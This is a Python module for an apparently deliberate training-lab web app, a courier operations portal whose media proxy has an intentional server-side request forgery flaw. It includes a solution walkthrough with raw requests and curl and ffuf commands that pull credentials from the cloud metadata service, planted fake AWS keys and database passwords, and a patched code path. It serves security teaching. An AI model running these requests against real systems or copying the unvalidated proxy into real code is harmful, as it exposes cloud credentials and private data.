"""Verado Courier - courier operations portal with proof-of-delivery media."""

import core
from core import esc, html_resp, json_resp, redirect, now, ago, short_date

KEY = "verado"
NAME = "Verado Courier"
PORT = 8302
THEME = "verado"
SERVER = "istio-envoy"
TAGLINE = "courier ops - media proxy with no validation"
COOKIE = "verado_session"

SOLUTION = {
    "title": "Two media-proxy endpoints fetch whatever URL you hand them, with no "
             "validation and no session required.",
    "severity": "critical",
    "cwe": "CWE-918 Server-Side Request Forgery",
    "source": [
        "https://hackerone.com/reports/2300358",
        "https://goziem.medium.com/my-first-case-of-ssrf-using-dirsearch-b916f0f1e94b",
    ],
    "accounts": [("d.okonkwo@verado.io", "Dispatch supervisor (you)")],
    "root_cause":
        "<p>Proof-of-delivery photos live in an object store on a different origin, so "
        "the front end asks the API to fetch them on its behalf. "
        "<code>/api/file-storage</code> takes the object URL as a query parameter, "
        "fetches it, and streams the bytes back. There is no allowlist, no range check "
        "and no scheme check - and because the media has to load before the courier "
        "signs in, the route sits outside the auth middleware.</p>"
        "<p><code>/proxy.stream</code> is the same function under an older name. It was "
        "left behind when the media service was rewritten, is linked from nothing, and "
        "is the more useful of the two because it renders the response inline instead "
        "of forcing a download.</p>"
        "<p>Both hand the full response body back to the caller, which makes this a "
        "full-read SSRF rather than a blind one - the difference between "
        "&quot;the server made a request&quot; and &quot;here are your production "
        "credentials&quot;.</p>",
    "code":
        "# apps/verado.py  ->  handle()\n"
        "if p in (\"/api/file-storage\", \"/proxy.stream\"):\n"
        "    target = req.q(\"url\") or req.q(\"origin\")\n"
        "    f = core.vfetch(target, NET, timeout=6.0)   # no allowlist, no range check\n"
        "    return core.Resp(f.status, f.body, f.ctype)\n"
        "\n"
        "# ...and both paths are listed above the session guard:\n"
        "PUBLIC_PATHS = (\"/login\", \"/api/file-storage\", \"/proxy.stream\", \"/assets/\")",
    "steps": [
        "Open a delivery on the <b>Deliveries</b> board and look at the proof-of-delivery "
        "photo in your proxy. It is not loaded from the CDN directly - the page requests "
        "<code>/api/file-storage?url=https://cdn.verado.io/pod/...</code>. A parameter "
        "that holds a whole URL and is fetched by the server is the entire bug class in "
        "one line.",
        "Swap the value for something you control: "
        "<code>/api/file-storage?url=http://&lt;id&gt;.oast.pingwire.test/pod.jpg</code>. "
        "The interaction appears on Pingwire (port 8320). Server-side fetch confirmed.",
        "Now check whether you get to read the response, not just cause it. Try "
        "<code>?url=https://www.google.com</code>. The HTML comes back in the response "
        "body. Full-read, not blind.",
        "Drop the session cookie entirely and repeat. It still works - the media routes "
        "were never behind the auth middleware, so this is reachable by anyone who knows "
        "the URL.",
        "Look for siblings. <code>/assets/app.js</code> still carries the migration "
        "shim from the old media service, with the legacy path commented out. Content "
        "discovery finds the same thing: <code>ffuf</code> with a small wordlist turns "
        "up <code>/proxy.stream</code>, and fuzzing its parameter name turns up "
        "<code>origin</code>.",
        "Point either one at the instance metadata service: "
        "<code>/proxy.stream?origin=http://169.254.169.254/latest/meta-data/</code>. "
        "Walk down to "
        "<code>iam/security-credentials/verado-media-prod</code> for the keys, and read "
        "<code>/latest/user-data</code> for the bootstrap script.",
    ],
    "requests": [
        ("The legitimate call the page makes",
         "GET /api/file-storage?url=https://cdn.verado.io/pod/PD-88214.jpg HTTP/1.1\n"
         "Host: 127.0.0.1.nip.io:8302"),
        ("Out-of-band proof",
         "GET /api/file-storage?url=http://YOURID.oast.pingwire.test/pod.jpg HTTP/1.1\n"
         "Host: 127.0.0.1.nip.io:8302"),
        ("Full read of an arbitrary host, no cookie",
         "GET /api/file-storage?url=https://www.google.com HTTP/1.1\n"
         "Host: 127.0.0.1.nip.io:8302"),
        ("The undocumented sibling",
         "GET /proxy.stream?origin=http://169.254.169.254/latest/meta-data/ HTTP/1.1\n"
         "Host: 127.0.0.1.nip.io:8302"),
        ("Credentials",
         "curl -s 'http://127.0.0.1.nip.io:8302/proxy.stream?origin="
         "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
         "verado-media-prod'"),
        ("Content discovery, the way it was actually found",
         "ffuf -u http://127.0.0.1.nip.io:8302/FUZZ -w wordlists/verado.txt -mc 200,302\n"
         "ffuf -u 'http://127.0.0.1.nip.io:8302/proxy.stream?FUZZ=https://google.com' \\\n"
         "     -w wordlists/params.txt -fs 26"),
    ],
    "impact":
        "<p>Unauthenticated full-read SSRF from the public internet. The IAM role "
        "attached to the media fleet can read every proof-of-delivery photo and "
        "signature in the estate - names, addresses and handwriting for every parcel "
        "the company has ever moved - and the user-data script hands over the Postgres "
        "credentials for the dispatch database on top.</p>",
    "fix":
        "<p>The patched build resolves the target and refuses anything in a reserved "
        "range, restricts the scheme to http/https, and only permits hosts on the media "
        "allowlist (<code>cdn.verado.io</code>). <code>/proxy.stream</code> is removed "
        "rather than fixed, because nothing has called it since the media service was "
        "rewritten. Both routes also move behind the session guard - an object proxy has "
        "no business being anonymous.</p>",
}

CREDS = {
    "Code": "Success",
    "LastUpdated": "2026-08-18T03:55:41Z",
    "Type": "AWS-HMAC",
    "AccessKeyId": "ASIAEXAMPLEZQ7T4LMXKV",
    "SecretAccessKey": "Kd7+Rq3ZmXt0BvYcE5nLpA1sWfHu8OiJgQrN6Tzx",
    "Token": "IQoJb3JpZ2luX2VjEBcaCWV1LXdlc3QtMSJHMEUCIF2sQ9pXnMvKzB4hTyRw"
             "cLdJa0EoNmVgZ1XuP8kYtQIhAJ7mWx2BvNcL5dRfTgYqKzE0sHnAiUoPjM",
    "Expiration": "2026-08-18T09:38:14Z",
}

USER_DATA = """#!/bin/bash
# verado media node - built by packer 2026-06-02
export PGHOST=dispatch-prod.cq81ka.eu-west-1.rds.amazonaws.com
export PGUSER=media_rw
export PGPASSWORD='Vr7$mQz2-Kd91xNp'
export POD_BUCKET=verado-pod-eu-west-1
export TWILIO_AUTH_TOKEN=9c1f4b7ae8d240a3b5e6172c9f8d3a40
/usr/local/bin/verado-media --config /etc/verado/media.yaml &
"""

NET = {
    "hosts": {
        "cdn.verado.io": "151.101.1.229",
        "dispatch-prod.internal": "10.12.0.40",
    },
    "services": {
        "169.254.169.254:80": core.aws_imds("verado-media-prod", CREDS, USER_DATA, {
            "/latest/meta-data/ami-id": "ami-04b71f9d1c8a20e73",
            "/latest/meta-data/instance-id": "i-07c4d1e93bf50a682",
            "/latest/meta-data/hostname": "ip-10-12-0-88.eu-west-1.compute.internal",
            "/latest/meta-data/local-ipv4": "10.12.0.88",
            "/latest/meta-data/security-groups": "verado-media-sg",
        }),
        "151.101.1.229:443": core.image_service("/pod/"),
        "10.12.0.40:5432": core.static_service({}, not_found_body="postgres"),
    },
}

ALLOWED_MEDIA = ("cdn.verado.io",)


def media_proxy(target):
    if core.fixed(KEY):
        scheme, host, port, path = core.split_url(target)
        if scheme not in ("http", "https"):
            return core.json_resp({"error": "unsupported_scheme"}, 400)
        lit = core.canon_ip(host)
        try:
            ip = lit or core.resolve(host, NET)
        except core.DNSError:
            return core.json_resp({"error": "unresolvable_host"}, 400)
        if core.is_private(ip) or host not in ALLOWED_MEDIA:
            return core.json_resp({"error": "destination_not_permitted"}, 403)
        f = core.vfetch(target, NET, timeout=6.0, source=NAME, pin=ip)
    else:
        # shipped build - whatever you send is what gets fetched
        f = core.vfetch(target, NET, timeout=6.0, source=NAME,
                        headers={"user-agent": "verado-media/2.3"})

    if f.error:
        return core.json_resp({"error": f.error, "detail": f.detail}, 502)
    r = core.Resp(f.status, f.body, f.ctype)
    r.header("Authorization", "Bearer undefined")
    r.header("Content-Disposition", "attachment; filename=\"file")
    r.header("X-Envoy-Upstream-Service-Time", str(int(f.elapsed * 1000)))
    return r


APP_JS = """/* verado ops console */
(function () {
  var MEDIA = '/api/file-storage?url=';
  // legacy media service, retired 2025-11 - kept until the last mobile build ages out
  // var MEDIA = '/proxy.stream?origin=';
  window.podUrl = function (key) {
    return MEDIA + encodeURIComponent('https://cdn.verado.io/pod/' + key + '.jpg');
  };
  document.querySelectorAll('img[data-pod]').forEach(function (el) {
    el.src = window.podUrl(el.getAttribute('data-pod'));
  });
})();
"""


def seed():
    t = now()
    return {
        "users": {
            "d.okonkwo@verado.io": {"id": "usr_331a", "name": "Dami Okonkwo",
                                    "email": "d.okonkwo@verado.io", "pw": core.PASSWORD,
                                    "role": "Dispatch supervisor",
                                    "joined": t - 220 * 86400},
            "m.eriksen@verado.io": {"id": "usr_9f02", "name": "Mette Eriksen",
                                    "email": "m.eriksen@verado.io", "pw": core.PASSWORD,
                                    "role": "Depot lead", "joined": t - 61 * 86400},
        },
        "deliveries": [
            {"id": "PD-88214", "to": "L. Hartmann", "addr": "Rue de Namur 41, Brussels",
             "courier": "Bilal Cherif", "state": "delivered", "at": t - 5400,
             "sig": True},
            {"id": "PD-88209", "to": "Fernbrook Coffee Ltd", "addr": "12 Wharf Road, Leeds",
             "courier": "Ana Sokolova", "state": "delivered", "at": t - 9200, "sig": True},
            {"id": "PD-88231", "to": "T. Kowalczyk", "addr": "ul. Piekna 8, Warsaw",
             "courier": "Bilal Cherif", "state": "in transit", "at": t - 1200,
             "sig": False},
            {"id": "PD-88240", "to": "Halden Group", "addr": "Storgata 3, Oslo",
             "courier": "Jonas Lind", "state": "failed", "at": t - 300, "sig": False},
            {"id": "PD-88198", "to": "S. Mbeki", "addr": "9 Loop Street, Cape Town",
             "courier": "Ana Sokolova", "state": "delivered", "at": t - 88000,
             "sig": True},
        ],
    }


def _db():
    return core.db(KEY)


def _me(req):
    uid = core.session_uid(req, KEY, COOKIE)
    return _db()["users"].get(uid) if uid else None


HEAD = """<style>
.vd-top{background:#0d9488;color:#fff;padding:0 22px;height:56px;display:flex;
 align-items:center;gap:20px}
.vd-top a{color:rgba(255,255,255,.86);font-weight:520}
.vd-top a.on,.vd-top a:hover{color:#fff;text-decoration:none}
.vd-brand{font-weight:750;font-size:16px;letter-spacing:-.01em;color:#fff}
.pod{width:82px;height:62px;border-radius:10px;background:#e6efed;object-fit:cover;
 border:1px solid var(--border)}
.st{font-size:11.5px;font-weight:650;padding:2px 9px;border-radius:999px}
.st.delivered{background:#dcfce7;color:#15803d}
.st.failed{background:#fee2e2;color:#b91c1c}
</style>"""


def _shell(me, active, title, inner):
    nav = [("/", "Deliveries"), ("/couriers", "Couriers"), ("/depots", "Depots")]
    links = "".join("<a class=\"" + ("on" if h == active else "") + "\" href=\"" + h
                    + "\">" + l + "</a>" for h, l in nav)
    body = ("<div class=\"vd-top\"><span class=\"vd-brand\">verado</span>" + links
            + "<div class=\"grow\"></div><span class=\"small\" "
            "style=\"color:rgba(255,255,255,.9)\">" + esc(me["name"]) + "</span>"
            "<a class=\"small\" href=\"/logout\">Sign out</a></div>"
            "<div class=\"wrap\">" + inner + "</div>"
            "<script src=\"/assets/app.js\"></script>")
    return html_resp(core.page(_M, title + " - " + NAME, body, HEAD))


def _login(err=""):
    body = ("<div class=\"narrow\"><div style=\"text-align:center;margin:0 0 20px\">"
            "<div style=\"font-size:26px;font-weight:750;color:#0d9488\">verado</div>"
            "<div class=\"small\">Courier operations</div></div>"
            + ("<div class=\"alert err\">" + esc(err) + "</div>" if err else "") +
            "<div class=\"card\"><div class=\"card-b\"><form method=\"post\">"
            "<div class=\"field\"><label>Email</label>"
            "<input class=\"input\" name=\"email\" autofocus></div>"
            "<div class=\"field\"><label>Password</label>"
            "<input class=\"input\" type=\"password\" name=\"password\"></div>"
            "<button class=\"btn wide\">Sign in</button></form></div></div></div>")
    return html_resp(core.page(_M, "Sign in - " + NAME, body, HEAD))


# Routes the auth middleware skips. Media has to load before the courier app
# has a session, so it was added here and never revisited.
PUBLIC_PATHS = ("/login", "/api/file-storage", "/proxy.stream", "/assets/")


def handle(req):
    db, p = _db(), req.path

    if p == "/assets/app.js":
        return core.text_resp(APP_JS, ctype="application/javascript; charset=utf-8")

    if p == "/api/file-storage":
        return media_proxy(req.q("url"))

    if p == "/proxy.stream":
        if core.fixed(KEY):
            return core.json_resp({"error": "gone"}, 410)
        return media_proxy(req.q("origin"))

    if p == "/login":
        if req.method == "GET":
            return redirect("/") if _me(req) else _login()
        u = db["users"].get(req.f("email", "").strip().lower())
        if not u or u["pw"] != req.f("password"):
            return _login("Invalid user name or password.")
        return core.start_session(redirect("/"), KEY, u["email"], COOKIE)

    if p == "/logout":
        return core.end_session(req, redirect("/login"), COOKIE)

    me = _me(req)
    if not me:
        return redirect("/login")

    if p == "/":
        rows = []
        for d in db["deliveries"]:
            cls = d["state"].replace(" ", "")
            rows.append("<tr><td><img class=\"pod\" data-pod=\"" + esc(d["id"])
                        + "\" alt=\"proof of delivery\"></td>"
                        "<td><b class=\"mono\">" + esc(d["id"]) + "</b><div class=\"tiny\">"
                        + ago(d["at"]) + "</div></td>"
                        "<td>" + esc(d["to"]) + "<div class=\"tiny\">" + esc(d["addr"])
                        + "</div></td><td>" + esc(d["courier"]) + "</td>"
                        "<td><span class=\"st " + cls + "\">" + esc(d["state"])
                        + "</span></td>"
                        "<td class=\"right small\">" + ("signed" if d["sig"] else "-")
                        + "</td></tr>")
        inner = ("<h1>Deliveries</h1><p class=\"small\">Today's board for the "
                 "Benelux and Nordics depots.</p><div class=\"card\"><table>"
                 "<tr><th>Proof</th><th>Ref</th><th>Recipient</th><th>Courier</th>"
                 "<th>State</th><th class=\"right\">Signature</th></tr>"
                 + "".join(rows) + "</table></div>")
        return _shell(me, "/", "Deliveries", inner)

    if p == "/couriers":
        names = sorted({d["courier"] for d in db["deliveries"]})
        rows = "".join("<tr><td><div class=\"flex\"><div class=\"avatar\">"
                       + esc(core.initials(n)) + "</div>" + esc(n) + "</div></td>"
                       "<td>" + str(sum(1 for d in db["deliveries"]
                                        if d["courier"] == n)) + " today</td>"
                       "<td class=\"small\">active</td></tr>" for n in names)
        inner = ("<h1>Couriers</h1><div class=\"card\"><table>"
                 "<tr><th>Name</th><th>Assigned</th><th>State</th></tr>"
                 + rows + "</table></div>")
        return _shell(me, "/couriers", "Couriers", inner)

    if p == "/depots":
        inner = ("<h1>Depots</h1><div class=\"grid g3\">"
                 "<div class=\"card stat\"><div class=\"k\">Brussels</div>"
                 "<div class=\"v\">412</div><div class=\"tiny\">parcels in hub</div></div>"
                 "<div class=\"card stat\"><div class=\"k\">Leeds</div>"
                 "<div class=\"v\">288</div><div class=\"tiny\">parcels in hub</div></div>"
                 "<div class=\"card stat\"><div class=\"k\">Oslo</div>"
                 "<div class=\"v\">96</div><div class=\"tiny\">parcels in hub</div></div>"
                 "</div>")
        return _shell(me, "/depots", "Depots", inner)

    return None


class _M:
    KEY = KEY
    NAME = NAME
    THEME = THEME
    PORT = PORT
